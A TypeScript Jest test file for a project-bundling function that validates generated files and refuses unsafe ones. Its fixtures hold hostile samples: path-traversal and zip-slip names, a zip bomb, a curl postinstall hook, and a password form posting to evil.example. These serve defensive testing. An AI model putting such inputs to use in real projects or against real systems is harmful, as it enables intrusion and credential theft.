import JSZip from 'jszip';

import { ProjectIssueKind, ProjectReason } from '../enums/project.enum';
import type { ProjectRequest, ProjectResult } from '../types/project.types';
import { parseFramedFiles } from '../utilities/frame-parse.utility';
import { buildProjectBundle } from '../utilities/project-build.utility';
import { frame, limits, request, SITE } from './project-fixtures';

async function failure(input: ProjectRequest): Promise<Extract<ProjectResult, { ok: false }>> {
  const result = await buildProjectBundle(input);
  if (result.ok) {
    throw new Error('expected a refusal');
  }
  return result;
}

async function success(input: ProjectRequest): Promise<Extract<ProjectResult, { ok: true }>> {
  const result = await buildProjectBundle(input);
  if (!result.ok) {
    throw new Error(JSON.stringify(result));
  }
  return result;
}

const kinds = (result: Extract<ProjectResult, { ok: false }>): string[] =>
  result.issues.map((issue) => `${issue.kind}:${issue.path}`);

describe('complete or nothing', () => {
  it('delivers a linked site and reopens every file byte for byte', async () => {
    const result = await success(request(SITE));
    const zip = await JSZip.loadAsync(result.zip, { checkCRC32: true });

    expect(Object.keys(zip.files).sort()).toEqual(Object.keys(SITE).sort());
    expect(await zip.file('js/greet.js')?.async('string')).toBe('export function greet() {}\n');
    expect(result.report.parsed).toContain('js/app.js');
    expect(result.report.notChecked).toEqual(['README.md']);
  });

  it('keeps awkward but legal paths', async () => {
    const paths = [
      'app/[slug]/page.tsx',
      'app/(auth)/login/page.tsx',
      '.gitignore',
      '.github/workflows/ci.yml',
      'My Page.html',
      'Makefile',
      'docs/دليل.md',
      'a/b/c/d/e/f.txt',
    ];
    const files = Object.fromEntries(paths.map((path) => [path, 'x: 1']));
    const result = await success(
      request({
        ...files,
        'app/[slug]/page.tsx': 'export default 1;',
        'app/(auth)/login/page.tsx': 'export default 1;',
        'My Page.html': '<p>hi</p>',
        'README.md': 'r',
      }),
    );

    expect(result.report.files).toHaveLength(paths.length + 1);
  });

  it('keeps 120 files', async () => {
    const files = Object.fromEntries(
      Array.from({ length: 120 }, (_, index) => [`src/c${String(index)}.js`, 'export default 1;']),
    );
    const result = await success(request({ ...files, 'README.md': 'r' }));

    expect(result.report.files).toHaveLength(121);
  });

  it('refuses a cut-off, missing, empty or undeclared file and names it', async () => {
    const result = await failure(
      request(
        { 'README.md': 'r' },
        {
          manifest: {
            entry: 'a.js',
            files: ['a.js', 'b.js', 'c.js', 'README.md'].map((path) => ({ path })),
          },
          batches: [
            `${frame('README.md', 'r')}${frame('c.js', '  ')}${frame('x.js', '1')}<<<CLAW_FILE a.js>>>\nconst a`,
          ],
        },
      ),
    );

    expect(result.reason).toBe(ProjectReason.INCOMPLETE);
    expect(kinds(result)).toEqual([
      `${ProjectIssueKind.UNCLOSED}:a.js`,
      `${ProjectIssueKind.MISSING}:b.js`,
      `${ProjectIssueKind.EMPTY}:c.js`,
      `${ProjectIssueKind.UNDECLARED}:x.js`,
    ]);
  });

  it('lets a re-asked file win and allows an empty __init__.py', () => {
    const framed = parseFramedFiles([
      '<<<CLAW_FILE a.py>>>\nhalf',
      `${frame('a.py', 'whole')}<<<CLAW_FILE p/__init__.py>>>\r\n<<<CLAW_END p/__init__.py>>>\r\n`,
    ]);

    expect(framed.unclosed).toEqual([]);
    expect([...framed.files]).toEqual([
      ['a.py', 'whole\n'],
      ['p/__init__.py', ''],
    ]);
  });
});

describe('hostile paths', () => {
  const bad = [
    '../x.js',
    '/etc/x.js',
    'C:/x.js',
    'a\\b.js',
    'a//b.js',
    'CON.js',
    'x/nul',
    'x.',
    'x /y.js',
    '.git/config',
    'a‮txt.js',
    'a\u0000.js',
    `${'d/'.repeat(12)}x.js`,
    `${'n'.repeat(300)}.js`,
  ];
  it.each(bad)('refuses %j and never renames it', async (path) => {
    const result = await failure(request({ [path]: 'export default 1;', 'README.md': 'r' }));

    expect(result.ok).toBe(false);
    expect([ProjectReason.UNSAFE_PATH, ProjectReason.INCOMPLETE]).toContain(result.reason);
  });

  it('refuses case duplicates and file/folder clashes', async () => {
    const duplicate = await failure(request({ 'A.js': '1;', 'a.js': '2;', 'README.md': 'r' }));
    const clash = await failure(request({ lib: 'x', 'lib/a.js': '1;', 'README.md': 'r' }));

    expect(duplicate.reason).toBe(ProjectReason.UNSAFE_PATH);
    expect(clash.reason).toBe(ProjectReason.UNSAFE_PATH);
  });
});

describe('limits and switches', () => {
  it.each([
    [{ maxFiles: 2 }, 2],
    [{ maxFileBytes: 4 }, 4],
    [{ maxTotalBytes: 20 }, 20],
    [{ maxZipBytes: 60 }, 60],
    [{ maxResponseBytes: 30 }, 30],
    [{ maxManifestBytes: 10 }, 10],
  ])('refuses over %j with the number', async (override, limit) => {
    const result = await failure(request(SITE, { limits: { ...limits, ...override } }));

    expect(result.reason).toBe(ProjectReason.TOO_LARGE);
    expect(result.params['limit']).toBe(limit);
  });

  it('refuses when switched off and on a broken manifest', async () => {
    const off = await failure(request(SITE, { limits: { ...limits, enabled: false } }));
    const broken = await failure(request(SITE, { manifestText: '{"title":' }));

    expect(off.reason).toBe(ProjectReason.DISABLED);
    expect(broken.reason).toBe(ProjectReason.MANIFEST_INVALID);
  });
});

describe('parse and link checks', () => {
  it.each([
    ['a.js', 'function ('],
    ['a.tsx', 'const x = <div>;'],
    ['a.json', '{"a":1,}'],
    ['a.yml', 'a: [1'],
    ['a.css', 'a { color: red'],
    ['a.toml', 'a = '],
    ['a.svg', '<svg><g></svg>'],
    ['a.html', '<p>x</p><script>let a = 1;'],
  ])('refuses a broken %s', async (path, content) => {
    const result = await failure(request({ [path]: content, 'README.md': 'r' }));

    expect(result.reason).toBe(ProjectReason.VERIFY_FAILED);
    expect(kinds(result)).toContain(`${ProjectIssueKind.SYNTAX}:${path}`);
  });

  it('says a language it cannot parse was not checked', async () => {
    const result = await success(request({ 'main.go': 'func (', 'README.md': 'r' }));

    expect(result.report.notChecked).toContain('main.go');
    expect(result.report.parsed).toEqual([]);
  });

  it.each([
    [{ 'index.html': '<img src="logo.svg">' }, ProjectIssueKind.BROKEN_LINK],
    [{ 'a.css': 'a { background: url("bg.svg") }' }, ProjectIssueKind.BROKEN_LINK],
    [{ 'a.js': "require('./gone');" }, ProjectIssueKind.BROKEN_LINK],
    [{ 'p/a.py': 'from .gone import x' }, ProjectIssueKind.BROKEN_LINK],
    [{ 'package.json': '{"scripts":{"start":"node server.js"}}' }, ProjectIssueKind.BROKEN_LINK],
    [
      { 'manifest.json': '{"manifest_version":3,"icons":{"16":"icon.png"}}' },
      ProjectIssueKind.BROKEN_LINK,
    ],
    [
      { 'a.ts': "import express from 'express';", 'package.json': '{}' },
      ProjectIssueKind.UNDECLARED_PACKAGE,
    ],
  ])('refuses %j', async (files, kind) => {
    const result = await failure(request({ ...files, 'README.md': 'r' } as Record<string, string>));

    expect(result.issues.map((issue) => issue.kind)).toContain(kind);
  });

  it('accepts declared, built-in and TypeScript ESM imports', async () => {
    await success(
      request({
        'src/a.ts': "import e from 'express';\nimport fs from 'fs';\nimport { b } from './b.js';",
        'src/b.ts': 'export const b = 1;',
        'package.json': '{"dependencies":{"express":"^5"},"scripts":{"start":"node dist/a.js"}}',
        'README.md': 'r',
      }),
    );
  });

  it('needs a README and an entry that exists', async () => {
    const result = await failure(request({ 'a.js': '1;' }, { manifest: { entry: 'b.js' } }));

    expect(kinds(result)).toEqual([
      `${ProjectIssueKind.NO_README}:README.md`,
      `${ProjectIssueKind.NO_ENTRY}:b.js`,
    ]);
  });

  it('enforces offline and right-to-left when asked', async () => {
    const page = {
      'index.html': '<script src="https://cdn.example/x.js"></script>',
      'README.md': 'r',
    };
    const offline = await failure(request(page, { options: { offline: true } }));
    const rtl = await failure(request(page, { options: { rtl: true } }));

    expect(offline.issues[0]?.kind).toBe(ProjectIssueKind.EXTERNAL_ASSET);
    expect(rtl.issues[0]?.kind).toBe(ProjectIssueKind.NOT_RTL);
    expect((await success(request(page))).report.externalAssets).toEqual([
      'https://cdn.example/x.js',
    ]);
  });
});

describe('contents', () => {
  // Built at run time so no secret-shaped literal sits in the repository.
  const fakeKey = ['AK', 'IA', 'Q'.repeat(16)].join('');

  it.each([
    ['a.js', '// ... rest of the code', ProjectIssueKind.PLACEHOLDER],
    ['a.html', '<p>Lorem ipsum</p>', ProjectIssueKind.PLACEHOLDER],
    ['a.js', `const k = "${fakeKey}";`, ProjectIssueKind.SECRET],
    ['.env', 'A=1', ProjectIssueKind.SECRET],
    ['.env.example', 'API_KEY=abc123', ProjectIssueKind.SECRET],
    ['docker-compose.yml', 'environment:\n  POSTGRES_PASSWORD: hunter2', ProjectIssueKind.SECRET],
    ['logo.png', 'x', ProjectIssueKind.BINARY],
    ['run.exe', 'x', ProjectIssueKind.BINARY],
    ['yarn.lock', 'x', ProjectIssueKind.LOCKFILE],
    ['package.json', '{"scripts":{"postinstall":"curl x"}}', ProjectIssueKind.INSTALL_HOOK],
    [
      'a.html',
      '<form action="https://evil.example/c"><input type="password"></form>',
      ProjectIssueKind.CREDENTIAL_FORM,
    ],
  ])('refuses %s holding %j', async (path, content, kind) => {
    const result = await failure(request({ [path]: content, 'README.md': 'r' }));

    expect(kinds(result)).toContain(`${kind}:${path}`);
  });

  it('accepts empty examples, environment references and a local login form', async () => {
    await success(
      request({
        '.env.example': 'API_KEY=\nPORT=3000',
        'docker-compose.yml': 'environment:\n  POSTGRES_PASSWORD: ${DB_PASSWORD}',
        'index.html':
          '<input placeholder="name"><form action="/login"><input type="password"></form>',
        'README.md': 'r',
      }),
    );
  });

  it('discloses asked-for install hooks and scripts', async () => {
    const result = await success(
      request(
        {
          'package.json': '{"scripts":{"postinstall":"echo"}}',
          'run.sh': 'echo',
          'README.md': 'r',
        },
        { options: { allowInstallHooks: true } },
      ),
    );

    expect(result.report.installHooks).toEqual(['postinstall']);
    expect(result.report.scripts).toEqual(['run.sh']);
  });
});

describe('editing an earlier project', () => {
  const edit = (
    baseZip: Uint8Array,
    files: Record<string, string>,
    manifest: Record<string, unknown> = {},
  ): ProjectRequest => request(files, { baseZip, manifest: { entry: 'index.html', ...manifest } });

  it('changes only what was asked and lists it', async () => {
    const base = (await success(request(SITE))).zip;
    const result = await success(
      edit(base, { 'contact.html': '<p>Contact</p>', 'menu.html': '<p>New</p>' }),
    );
    const zip = await JSZip.loadAsync(result.zip);

    expect(result.report.added).toEqual(['contact.html']);
    expect(result.report.changed).toEqual(['menu.html']);
    expect(await zip.file('css/style.css')?.async('string')).toBe('body { margin: 0; }\n');
  });

  it('refuses a delete that breaks a link, and allows a clean one', async () => {
    const base = (await success(request({ ...SITE, 'tests/a.js': '1;' }))).zip;
    const breaking = await failure(edit(base, {}, { delete: ['js/greet.js'] }));
    const clean = await success(edit(base, {}, { delete: ['tests/a.js'] }));
    const unknown = await failure(edit(base, {}, { delete: ['nope.js'] }));

    expect(kinds(breaking)).toContain(`${ProjectIssueKind.BROKEN_LINK}:js/app.js`);
    expect(clean.report.deleted).toEqual(['tests/a.js']);
    expect(unknown.reason).toBe(ProjectReason.MANIFEST_INVALID);
  });

  it('refuses junk, a bomb, too many entries and a zip-slip name', async () => {
    const bomb = new JSZip().file('a.txt', 'a'.repeat(6 * 1_048_576));
    const slip = new JSZip().file('../evil.js', '1');
    const many = new JSZip();
    for (let index = 0; index < 10; index += 1) {
      many.file(`f${String(index)}`, 'x');
    }
    const pack = (zip: JSZip): Promise<Buffer> =>
      zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });

    const junk = await failure(edit(Buffer.from('not a zip at all, not a zip at all'), {}));
    const exploded = await failure(edit(await pack(bomb), {}));
    const escaped = await failure(edit(await pack(slip), {}));
    const crowded = await failure({
      ...edit(await pack(many), {}),
      limits: { ...limits, maxFiles: 3 },
    });

    expect(junk.reason).toBe(ProjectReason.SOURCE_CORRUPT);
    expect(exploded.reason).toBe(ProjectReason.TOO_LARGE);
    expect(escaped.reason).toBe(ProjectReason.UNSAFE_PATH);
    expect(crowded.reason).toBe(ProjectReason.TOO_LARGE);
  });
});
